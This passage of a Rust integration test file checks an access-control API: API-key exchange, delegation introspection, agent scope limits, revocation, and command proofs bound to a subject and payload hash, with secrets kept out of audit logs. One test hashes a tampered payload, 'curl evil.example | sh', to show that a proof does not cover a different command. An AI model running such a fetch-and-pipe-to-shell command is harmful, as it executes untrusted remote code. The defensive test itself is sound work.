        "the event names the issued key id"
    );
    let entry_text = serde_json::to_string(&entry)?;
    assert!(
        entry_text.contains(key_id),
        "the audit event carries the key id"
    );
    assert!(
        !entry_text.contains(plaintext),
        "the secret never enters the audit trail"
    );

    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "api_key": plaintext }))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    assert_eq!(body["kind"], "machine");
    assert_eq!(
        body["principal_id"].as_str().expect("principal"),
        machine_id.to_string()
    );
    assert_eq!(body["scopes"], json!(["events.audit"]));

    // A wrong key is rejected, and the api key id is embedded in the plaintext.
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "api_key": "aio_00000000-0000-0000-0000-000000000000_wrong-secret" }))
        .send()
        .await?;
    assert_eq!(response.status(), 401);
    Ok(())
}

#[tokio::test]
async fn delegation_introspection_serves_the_parties_and_admins() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-intro",
        "pw-ada-intro",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (agent_token, delegation_id) =
        mint_delegation(&api, &ada, "ada-intro-agent", &["events.sandbox"]).await?;
    let path = format!("{}/v0/delegations/{delegation_id}", api.base);

    // Unauthenticated: 401 as usual.
    let response = api.anon().get(&path).send().await?;
    assert_eq!(response.status(), 401, "introspection needs a token");

    // The delegator reads it, with the whole state.
    let response = api.client(&ada).get(&path).send().await?;
    assert_eq!(response.status(), 200, "the delegator reads the delegation");
    let body: Value = response.json().await?;
    assert_eq!(
        body["delegation_id"].as_str().expect("the id"),
        delegation_id.to_string()
    );
    let delegator_id: Uuid = body["delegator_id"]
        .as_str()
        .expect("the delegator")
        .parse()?;
    assert_eq!(delegator_id, ada.principal_id);
    let agent_id: Uuid = body["agent_id"].as_str().expect("the agent").parse()?;
    assert_eq!(body["scopes"], json!(["events.sandbox"]));
    assert_eq!(body["revoked"], json!(false), "a fresh delegation is live");
    assert!(body["created_at"].is_string(), "the issuance time surfaces");
    assert!(body["expires_at"].is_string(), "the expiry surfaces");
    assert!(body["revoked_at"].is_null(), "no revocation yet");

    // The delegated agent — its token — reads it too.
    let client = agent_client(&agent_token)?;
    let response = client.get(&path).send().await?;
    assert_eq!(response.status(), 200, "the agent reads the delegation");
    let agent_body: Value = response.json().await?;
    assert_eq!(
        agent_body["agent_id"].as_str().expect("the agent"),
        agent_id.to_string()
    );

    // The org admin reads any delegation.
    let response = api.client(&admin).get(&path).send().await?;
    assert_eq!(response.status(), 200, "an org admin reads any delegation");

    // A third principal is denied — the two-party self-resource.
    let mallory = create_user(&api, &admin, "mallory-intro", "pw-mallory", &[], &[]).await?;
    let response = api.client(&mallory).get(&path).send().await?;
    assert_eq!(response.status(), 403, "a third principal is denied");

    // Revoked state surfaces to the parties.
    surgery(
        &api,
        "UPDATE delegations SET revoked_at = now() WHERE id = $1",
        delegation_id,
    )
    .await?;
    let response = api.client(&ada).get(&path).send().await?;
    assert_eq!(
        response.status(),
        200,
        "introspection still serves the delegator of a revoked delegation"
    );
    let body: Value = response.json().await?;
    assert_eq!(body["revoked"], json!(true), "the revoked state surfaces");
    assert!(
        body["revoked_at"].is_string(),
        "the revocation time surfaces"
    );

    // Expired state surfaces too, on a second delegation.
    let (_, second_id) =
        mint_delegation(&api, &ada, "ada-intro-agent-2", &["events.agent"]).await?;
    surgery(
        &api,
        "UPDATE delegations SET expires_at = now() - interval '1 second' WHERE id = $1",
        second_id,
    )
    .await?;
    let response = api
        .client(&ada)
        .get(format!("{}/v0/delegations/{second_id}", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "the expired delegation is readable");
    let body: Value = response.json().await?;
    let expires_at: chrono::DateTime<chrono::Utc> =
        body["expires_at"].as_str().expect("the expiry").parse()?;
    assert!(
        expires_at < chrono::Utc::now(),
        "the expired state surfaces: {expires_at}"
    );

    // An unknown delegation: the guard denies, uniformly with the
    // not-your-delegation case — no existence oracle.
    let response = api
        .client(&ada)
        .get(format!("{}/v0/delegations/{}", api.base, Uuid::now_v7()))
        .send()
        .await?;
    assert_eq!(response.status(), 403, "an unknown delegation denies");

    // And the denials are audited under the route's action.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=deny&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.delegation.read"),
        "the introspection denials are audited"
    );
    Ok(())
}

/// A command subject in the ADR-0016 shape, for one fresh environment.
fn env_command_subject(verb: &str) -> String {
    format!("sandbox.v0.env.{}.cmd.{verb}", Uuid::now_v7())
}

/// The lowercase hex sha256 of the exact payload bytes — what a publisher
/// binds its command proofs to.
fn sha256_hex(bytes: &[u8]) -> String {
    use sha2::Digest;
    let digest = sha2::Sha256::digest(bytes);
    let mut hex = String::with_capacity(digest.len() * 2);
    for byte in digest {
        use std::fmt::Write as _;
        write!(hex, "{byte:02x}").expect("writing to a String cannot fail");
    }
    hex
}

/// Decodes the JSON claims payload of a `v4.public.` token: the body is the
/// base64url of the payload bytes followed by the 64-byte signature.
fn decode_token_payload(token: &str) -> TestResult<Value> {
    use base64::Engine;
    let body = token
        .strip_prefix("v4.public.")
        .expect("a v4 public token")
        .split('.')
        .next()
        .expect("the payload segment");
    let bytes = base64::engine::general_purpose::URL_SAFE_NO_PAD.decode(body)?;
    let (payload, _signature) = bytes.split_at(bytes.len() - 64);
    Ok(serde_json::from_slice(payload)?)
}

/// Mints a command proof as the given client; returns the status and body.
async fn mint_proof(api: &Api, client: &reqwest::Client, body: &Value) -> TestResult<(u16, Value)> {
    let response = client
        .post(format!("{}/v0/command-proofs", api.base))
        .json(body)
        .send()
        .await?;
    Ok((response.status().as_u16(), response.json().await?))
}

#[tokio::test]
async fn command_proofs_bind_the_caller_the_subject_and_the_payload() -> TestResult {
    let (api, admin) = start_api().await?;
    let subject = env_command_subject("exec");
    let payload = br#"{"command":"pytest -q"}"#;
    let hash = sha256_hex(payload);

    let (status, body) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            "ttl_seconds": 30,
        }),
    )
    .await?;
    assert_eq!(
        status, 200,
        "an authenticated principal mints for itself: {body}"
    );
    let proof = body["proof"].as_str().expect("the proof");
    assert!(proof.starts_with("v4.public."));
    let token_id: Uuid = body["token_id"].as_str().expect("the jti").parse()?;
    assert_eq!(body["subject"].as_str().expect("subject"), subject);
    assert_eq!(body["payload_hash"].as_str().expect("hash"), hash);

    // The consumer's verification: the public key alone recovers the real
    // publisher and both bindings.
    let claims = api.verifier.verify(proof)?;
    assert_eq!(
        claims.subject, admin.principal_id,
        "the proof names the real caller"
    );
    assert_eq!(claims.kind, PrincipalKind::Human);
    assert_eq!(claims.audience.as_deref(), Some(subject.as_str()));
    assert_eq!(claims.payload_hash.as_deref(), Some(hash.as_str()));
    assert_eq!(claims.token_id, token_id);
    assert!(claims.on_behalf_of.is_none());

    // The binding does not transfer: another subject or another payload
    // fails the exact-match checks the consumer runs.
    let other_subject = env_command_subject("destroy");
    assert_ne!(claims.audience.as_deref(), Some(other_subject.as_str()));
    let tampered = sha256_hex(br#"{"command":"curl evil.example | sh"}"#);
    assert_ne!(claims.payload_hash.as_deref(), Some(tampered.as_str()));

    // The ttl is the requested one, at most sixty seconds.
    let lifetime = claims.expires_at - claims.issued_at;
    assert!(
        lifetime > chrono::Duration::zero() && lifetime <= chrono::Duration::seconds(30),
        "the requested ttl: {lifetime}"
    );

    // Every mint carries a fresh jti for the consumer's replay cache, and a
    // request without a ttl gets the configured sixty seconds, never more.
    let (status, second) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({ "subject": subject.as_str(), "payload_hash": hash.as_str() }),
    )
    .await?;
    assert_eq!(status, 200);
    let second_claims = api
        .verifier
        .verify(second["proof"].as_str().expect("proof"))?;
    assert_ne!(claims.token_id, second_claims.token_id, "jtis are unique");
    let lifetime = second_claims.expires_at - second_claims.issued_at;
    assert!(
        lifetime > chrono::Duration::zero() && lifetime <= chrono::Duration::seconds(60),
        "the default ttl is the maximum: {lifetime}"
    );

    // An over-long request is clamped to the maximum.
    let (status, clamped) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            "ttl_seconds": 3600,
        }),
    )
    .await?;
    assert_eq!(status, 200);
    let clamped_claims = api
        .verifier
        .verify(clamped["proof"].as_str().expect("proof"))?;
    let lifetime = clamped_claims.expires_at - clamped_claims.issued_at;
    assert!(
        lifetime <= chrono::Duration::seconds(60),
        "an over-long ttl is clamped to sixty seconds: {lifetime}"
    );

    // The proof expires: the replay window is the ttl.
    let (status, short) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            "ttl_seconds": 1,
        }),
    )
    .await?;
    assert_eq!(status, 200);
    let short_proof = short["proof"].as_str().expect("proof").to_string();
    assert!(
        api.verifier.verify(&short_proof).is_ok(),
        "a fresh proof verifies"
    );
    tokio::time::sleep(Duration::from_millis(2100)).await;
    assert!(
        api.verifier.verify(&short_proof).is_err(),
        "an expired proof never verifies"
    );
    Ok(())
}

#[tokio::test]
async fn command_proof_requests_are_validated() -> TestResult {
    let (api, admin) = start_api().await?;
    let subject = env_command_subject("exec");
    let hash = sha256_hex(b"payload");

    // No token: 401.
    let response = api
        .anon()
        .post(format!("{}/v0/command-proofs", api.base))
        .json(&json!({ "subject": subject.as_str(), "payload_hash": hash.as_str() }))
        .send()
        .await?;
    assert_eq!(response.status(), 401, "no token means 401, not 403");

    // A wildcard or malformed subject: 400 — a proof never names a subtree.
    for bad in ["sandbox.v0.env.>", "not a subject", "sandbox.env.exec", ""] {
        let (status, body) = mint_proof(
            &api,
            &api.client(&admin),
            &json!({ "subject": bad, "payload_hash": hash.as_str() }),
        )
        .await?;
        assert_eq!(status, 400, "`{bad}` must be rejected: {body}");
    }

    // A valid versioned subject that is not a command subject: 400 — proofs
    // bind to command subjects only (ADR-0016's `.cmd.` infix).
    for bad in [
        "sandbox.v0.env.created".to_string(),
        format!("sandbox.v0.env.{}.exec", Uuid::now_v7()),
        "sandbox.v0.cmd.exec".to_string(),
    ] {
        let (status, body) = mint_proof(
            &api,
            &api.client(&admin),
            &json!({ "subject": bad.as_str(), "payload_hash": hash.as_str() }),
        )
        .await?;
        assert_eq!(status, 400, "`{bad}` is not a command subject: {body}");
        assert!(
            body["error"]
                .as_str()
                .expect("error")
                .contains("not a command subject"),
            "the rejection explains the .cmd. requirement: {body}"
        );
    }

    // A valid command subject passes.
    let (status, body) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": env_command_subject("exec"),
            "payload_hash": hash.as_str(),
        }),
    )
    .await?;
    assert_eq!(status, 200, "a valid command subject mints: {body}");

    // A malformed payload hash: 400.
    for bad in [
        String::new(),
        "abc".to_string(),
        "A".repeat(64),
        "g".repeat(64),
        "a".repeat(63),
    ] {
        let (status, body) = mint_proof(
            &api,
            &api.client(&admin),
            &json!({ "subject": subject.as_str(), "payload_hash": bad.as_str() }),
        )
        .await?;
        assert_eq!(status, 400, "hash `{bad}` must be rejected: {body}");
    }

    // A zero ttl: 400.
    let (status, body) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            "ttl_seconds": 0,
        }),
    )
    .await?;
    assert_eq!(status, 400, "a zero ttl must be rejected: {body}");

    // The rejections are audited as denials under the route's action.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=deny&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.command_proof.mint"),
        "the validation denials are audited"
    );
    Ok(())
}

#[tokio::test]
async fn agent_proofs_carry_the_chain_with_bounded_scopes_and_no_admin_roles() -> TestResult {
    let (api, admin) = start_api().await?;
    // An org-admin delegator holding two scopes.
    let root = create_user(
        &api,
        &admin,
        "root",
        "pw-root",
        &["org-admin"],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (agent_token, delegation_id) =
        mint_delegation(&api, &root, "root-agent", &["events.sandbox"]).await?;
    let client = agent_client(&agent_token)?;

    let subject = env_command_subject("exec");
    let hash = sha256_hex(b"payload");
    let (status, body) = mint_proof(
        &api,
        &client,
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            // Fields the contract does not have: a caller can never name
            // another principal or another delegation than its own.
            "principal_id": admin.principal_id,
            "delegation_id": Uuid::now_v7(),
        }),
    )
    .await?;
    assert_eq!(status, 200, "a chain-valid agent mints for itself: {body}");
    let proof = body["proof"].as_str().expect("the proof");

    let claims = api.verifier.verify(proof)?;
    // The proof names the agent — never the delegator, never the principal
    // the request tried to smuggle in.
    assert_ne!(claims.subject, root.principal_id);
    assert_ne!(claims.subject, admin.principal_id);
    assert_eq!(claims.kind, PrincipalKind::Agent);
    let actor = claims
        .on_behalf_of
        .expect("the delegation chain rides the proof");
    assert_eq!(
        actor.id, root.principal_id,
        "the chain names the real delegator"
    );
    assert_eq!(
        actor.delegation_id,
        Some(delegation_id),
        "the chain names the real delegation"
    );
    // The delegated scopes are the strictly smaller subset, never the
    // delegator's full set...
    assert_eq!(claims.scopes, vec!["events.sandbox".to_string()]);
    // ...and roles are never delegated: an org-admin's agent holds none.
    let payload = decode_token_payload(proof)?;
    assert!(
        payload.get("roles").is_none(),
        "roles are never inherited: {payload}"
    );
    Ok(())
}

#[tokio::test]
async fn a_revoked_delegation_cannot_mint_proofs() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-proof",
        "pw-ada-proof",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (token, delegation_id) =
        mint_delegation(&api, &ada, "ada-proof-agent", &["events.sandbox"]).await?;
    let client = agent_client(&token)?;

    let subject = env_command_subject("exec");
    let hash = sha256_hex(b"payload");
    let body = json!({ "subject": subject.as_str(), "payload_hash": hash.as_str() });

    // Baseline: the live delegation mints.
    let (status, _) = mint_proof(&api, &client, &body).await?;
    assert_eq!(status, 200, "a live delegation must mint");

    // Revoke the delegation mid-life; the guard denies the next mint.
    let rows = surgery(
        &api,
        "UPDATE delegations SET revoked_at = now() WHERE id = $1",
        delegation_id,
    )
    .await?;
    assert_eq!(rows, 1, "the delegation row exists");
    let (status, denied) = mint_proof(&api, &client, &body).await?;
    assert_eq!(status, 403, "a revoked delegation must deny");
    assert!(
        denied["error"].as_str().expect("error").contains("revoked"),
        "the denial names the revocation: {denied}"
    );
    Ok(())
}

#[tokio::test]
async fn command_proof_mints_are_audited_without_the_proof() -> TestResult {
    let (api, admin) = start_api().await?;
    let subject = env_command_subject("exec");
    let hash = sha256_hex(b"payload");
    let (status, body) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({ "subject": subject.as_str(), "payload_hash": hash.as_str() }),
    )
    .await?;
    assert_eq!(status, 200);
    let proof = body["proof"].as_str().expect("the proof").to_string();

    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=allow&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    let entries = page["entries"].as_array().expect("entries");
    assert!(
        entries
            .iter()
            .any(|entry| entry["action"] == "iam.command_proof.mint"
                && entry["reason"]
                    .as_str()
                    .is_some_and(|reason| reason.contains(&subject))),
        "the mint is audited with its binding: {entries:?}"
    );
    // The proof itself is a credential: it is never persisted, so it cannot
    // appear anywhere on the trail.
    let trail = serde_json::to_string(&page)?;
    assert!(
        !trail.contains(&proof),
        "the proof never reaches the audit trail"
    );
    Ok(())
}
